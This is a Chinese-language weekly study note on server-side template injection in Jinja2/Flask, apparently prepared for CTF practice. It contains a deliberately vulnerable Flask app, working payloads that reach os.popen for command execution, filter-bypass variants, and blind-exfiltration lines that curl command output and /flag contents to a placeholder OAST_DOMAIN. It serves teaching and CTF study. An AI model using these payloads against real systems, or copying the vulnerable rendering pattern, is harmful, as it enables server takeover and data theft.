# week5

------

## 上周汇总

ssti学习

------

## 下周期望

ssti题目

------

## 内容分享

## SSTI（服务端模板注入）

### 模板与模板引擎：

网页要显示的内容一般为固定骨架加动态数据，如标题、用户名、分数这些位置。这个固定骨架就是**模板**，挖好的空位是占位符。后端将数据填进占位符、渲染成完整 html 再返回的过程，由**模板引擎**完成。

模板引擎按语言分，常见的有：

| 后端语言 | 常见模板引擎                                |
| -------- | ------------------------------------------- |
| Python   | Jinja2（Flask 默认）、Django Template、Mako |
| PHP      | Twig、Smarty                                |
| Java     | FreeMarker、Velocity、Thymeleaf             |
| Node.js  | EJS、Pug、Handlebars                        |

Python 的 Jinja2，是ctf中最常见的，因为 Flask 默认用它，所以下面以 Jinja2 为主。

### **两种语法**：

Jinja2 模板里有两套括号，但其作用不同：

- `{{ ... }}`：表达式，值会输出到页面上，相当于模板里的 print
- `{% ... %}`：语句，负责 if、for 这类流程控制，本身不输出内容

```jinja
{% for s in scores %}
    <li>{{ s }}</li>
{% endfor %}
```

`{% for %}` 控制循环，`{{ s }}` 负责把每一轮的值打印出来。`{% %}` 后面要带冒号收尾，与普通 Python 的 for 写法一致。

### **注入**：

模板引擎会**执行** `{{ }}` 里的表达式。所以关键在于用户输入是作为数据传入，还是被拼进了模板本身。

例如

```python
from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.route("/")
def index():
    name = request.args.get("name", "")
    return render_template_string("你好 " + name)

app.run()
```

`render_template_string("你好 " + name)` 把用户输入直接拼进了模板字符串，这时候访问

```
http://TARGET/?name={{7*7}}
```

页面回显

```
你好 49
```

`49` 出现说明输入的 `{{ }}` 被当成代码执行了，这就是 SSTI。

SSTI 的成因和 sql 注入一致：**数据和代码混在同一个字符串里，没有分开**。

### **探测与引擎识别**：

确认存在注入，确认引擎类型

| payload               | 作用                  | 期望回显                        |
| --------------------- | --------------------- | ------------------------------- |
| `{{7*7}}`             | 通用存在性探测        | `49`                            |
| `{{7*'7'}}`           | 区分 Jinja2 / Twig    | `7777777` = Jinja2，`49` = Twig |
| `{{config}}`          | 确认 Flask            | 一大串配置，含 SECRET_KEY       |
| `{{self}}`            | 确认 Jinja2           | `<TemplateReference None>`      |
| `{{$smarty.version}}` | 确认 Smarty           | 版本号                          |
| `${7*7}`              | FreeMarker / Velocity | `49`                            |
| `#{7*7}`              | FreeMarker            | `49`                            |
| `<%= 7*7 %>`          | EJS / ERB             | `49`                            |

`{{7*'7'}}` 的原理是两边语言对乘号的处理不同：Python 里数字乘字符串是重复拼接，得到 `7777777`；PHP 会先把字符串转成数字，得到 `49`。

因此整体流程为`{{7*7}}` 看有无 → `{{7*'7'}}` 分语言 → `{{config}}` 确认 Flask。

### **Jinja2 的利用链原理**：

模板里的表达式在服务端 Python 环境执行，所以能访问对象的内部属性。整个链条分四步。

**拿到类**

```jinja
{{ ''.__class__ }}
```

回显

```
<class 'str'>
```

`__class__` 返回对象所属的类。任何对象都能用。

**拿到父类**

```jinja
{{ ''.__class__.__mro__ }}
```

回显

```
(<class 'str'>, <class 'object'>)
```

`__mro__` 是方法解析顺序，即这个类的继承链。Python 里所有类最终都继承 `object`，所以取下标 `[1]` 就得到 object。注意返回值是元组，用下标访问，和列表一样从 0 开始。

**拿到所有子类**

```jinja
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

回显

```
[<class 'type'>, <class 'weakref'>, <class 'bytearray_iterator'>, ...]
```

`object.__subclasses__()` 返回当前 Python 进程里已加载的所有类。这一步的意义是：类里有不少内部导入过 os、subprocess 模块，可以从它们身上摸到命令执行能力。

**摸到 os**

任意类 → `.__init__`（初始化函数）→ `.__globals__`（该函数所在模块的全局命名空间，类型是字典）→ 从字典里取 `os` → 调 `popen`：

```jinja
{{ ''.__class__.__mro__[1].__subclasses__()[下标].__init__.__globals__['os'].popen('id').read() }}
```

`[下标]` 指的是那一大串里的第几个。这个值每台机器、每个 Python 版本都不同，所以需要自己数：将 `__subclasses__()` 的完整回显复制，CTRL+f`os._wrap_close` 或 `subprocess.Popen`，看它排在第几位。

`.read()` 是必须的，否则 `popen` 返回的是文件对象而不是命令输出。

### **常用短链**：

大多时候数下标太慢，Flask 会把一批对象直接放进模板的全局变量里，可以直接当作跳板：

```jinja
{{ config }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
{{ lipsum.__globals__['os'].popen('id').read() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ url_for.__globals__['os'].popen('id').read() }}
{{ get_flashed_messages.__globals__['os'].popen('id').read() }}
{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

`.__globals__.os` 是点号取字典的写法，等价于 `['os']`。

`__builtins__` 是内置函数字典，里面有 eval、exec、open、`__import__`，：

```jinja
{{ ''.__class__.__mro__[1].__subclasses__()[下标].__init__.__globals__['__builtins__']['eval']('__import__("os").popen("id").read()') }}
```

（前几条被过滤用这条）

### 整体流程

测试环境用前面那段错误代码，本地起 Flask 服务。

1. `?name={{7*7}}` → `49`，确认注入存在
2. `?name={{7*'7'}}` → `7777777`，确认是 Jinja2
3. `?name={{config}}` → 回显 `<Config {...}>`，确认 Flask，顺便记下 SECRET_KEY
4. `?name={{lipsum.__globals__['os'].popen('ls').read()}}` → 列目录
5. `?name={{lipsum.__globals__['os'].popen('cat /flag').read()}}` → 读 flag

第 4 步报 `'lipsum' is undefined`，说明不是 Flask 环境或全局变量被清掉了，退回 object 那条通用链数下标。

`os` 被过滤时改用 `__import__`：

```jinja
{{ lipsum.__globals__['__builtins__']['__import__']('os').popen('ls').read() }}
```

`popen` 被过滤时改用 `eval`：

```jinja
{{ lipsum.__globals__['__builtins__']['eval']('__import__("os").system("ls")') }}
```

### **过滤与绕过**：

题目会上黑名单，禁掉 `__`、`os`、`.`、`class`、`system` 这些。这里只有两种方法：换写法、拆字符。

**用 attr 过滤器代替点号**（`.` 被禁时用）

`|attr('名字')` 等价于点号取属性：

```jinja
{{ ()|attr('__class__')|attr('__mro__')|attr('__getitem__')(1)|attr('__subclasses__')() }}
```

这串与 `''.__class__.__mro__[1].__subclasses__()` 完全等价，只是把 `.` 和 `[]` 换成了过滤器。

**拆字符串拼接**

```jinja
{{ ''['__clas' + 's__'] }}
{{ ''['\x5f\x5fclass\x5f\x5f'] }}
```

`\x5f` 是下划线的十六进制写法，拼起来是 `__class__`，但源码里没有连续两个下划线，能过 `__` 的检测。

**用 request 传参**

模板里只写取值，敏感字符串用 url 参数带进去：

```jinja
{{ request|attr(request.args.a)|attr(request.args.b)|attr(request.args.c) }}
```

请求 `?a=__class__&b=__mro__&c=__subclasses__`，模板里无敏感词。

直接传命令：

```jinja
{{ request.application.__globals__.__builtins__.__import__(request.args.m).popen(request.args.c).read() }}
```

请求 `?m=os&c=id`。

**`{{ }}` 被禁时用 print 语句**（只过滤 `{{` ）

```jinja
{% print(7*7) %}
```

Jinja2 支持这个语句，输出和 `{{ }}` 一样。只过滤 `{{` 的题用这个。

**引号被禁**

`request.args.a` 取到的本身就是字符串，不需要引号；也可以用字典键的点写法，`{'a':1}.a` 能直接取到值。

### **盲打：无回显**：

提交后没有回显时，靠时间和外带两种方式判断。

**时间盲**

```jinja
{% for i in range(100000000) %}{% endfor %}
```

页面响应明显变慢说明模板被执行。加条件就是布尔盲：

```jinja
{% if config.SECRET_KEY|length > 10 %}{% for i in range(100000000) %}{% endfor %}{% endif %}
```

**外带**

让服务器主动请求自己的地址，把结果带出来：

```jinja
{{ lipsum.__globals__['os'].popen('curl http://OAST_DOMAIN/`id`').read() }}
{{ lipsum.__globals__['os'].popen('curl http://OAST_DOMAIN/$(cat /flag|base64 -w0)').read() }}
```

反引号和 `$( )` 会把命令结果拼进 url。命令里的空格被过滤时换成 `${IFS}`。用 dnslog 类平台看解析记录即可。

### **与 XSS 的区别**：

两者都是输入被当代码执行，执行位置不同：

|          | SSTI                         | XSS                              |
| -------- | ---------------------------- | -------------------------------- |
| 执行位置 | 服务端 Python 环境           | 用户浏览器                       |
| 作用     | 读文件、执行命令、控制服务器 | 窃取 cookie、篡改页面、钓鱼      |
| 标志     | `{{7*7}}` 回显 `49`          | `<script>alert(1)</script>` 弹框 |

`{{7*7}}` 在浏览器里只是四个字符，只有服务端会计算它；`<script>` 只有浏览器认，服务端只会原样输出。判断时看回显内容就能分清。

### 整体框架

| 环节         | 内容                                                         |
| ------------ | ------------------------------------------------------------ |
| 模板引擎作用 | 模板加数据渲染成页面                                         |
| 两种括号     | `{{ }}` 输出值，`{% %}` 控制流程                             |
| 成因         | 用户输入被拼进模板字符串                                     |
| 第一步       | `{{7*7}}` → `49`                                             |
| 分引擎       | `{{7*'7'}}` → `7777777` 是 Jinja2，`49` 是 Twig              |
| 确认 Flask   | `{{config}}`                                                 |
| 链条思路     | 类 → `__mro__` → `__subclasses__()` → `__init__.__globals__` → `['os']` → `popen` |
| 短链跳板     | `config`、`lipsum`、`cycler`、`url_for`、`request`           |
| 绕过滤       | `\|attr()`、字符串拼接、`\x5f`、`request.args` 传参、`{% print %}` |
| 无回显       | 时间盲、外带 dnslog                                          |
| 正确写法     | `render_template_string("你好 {{ name }}", name=name)`       |

其实本质就是**数据被当成了代码执行**。与 sql 注入同属一类问题，区别只在于执行发生在模板引擎这一层。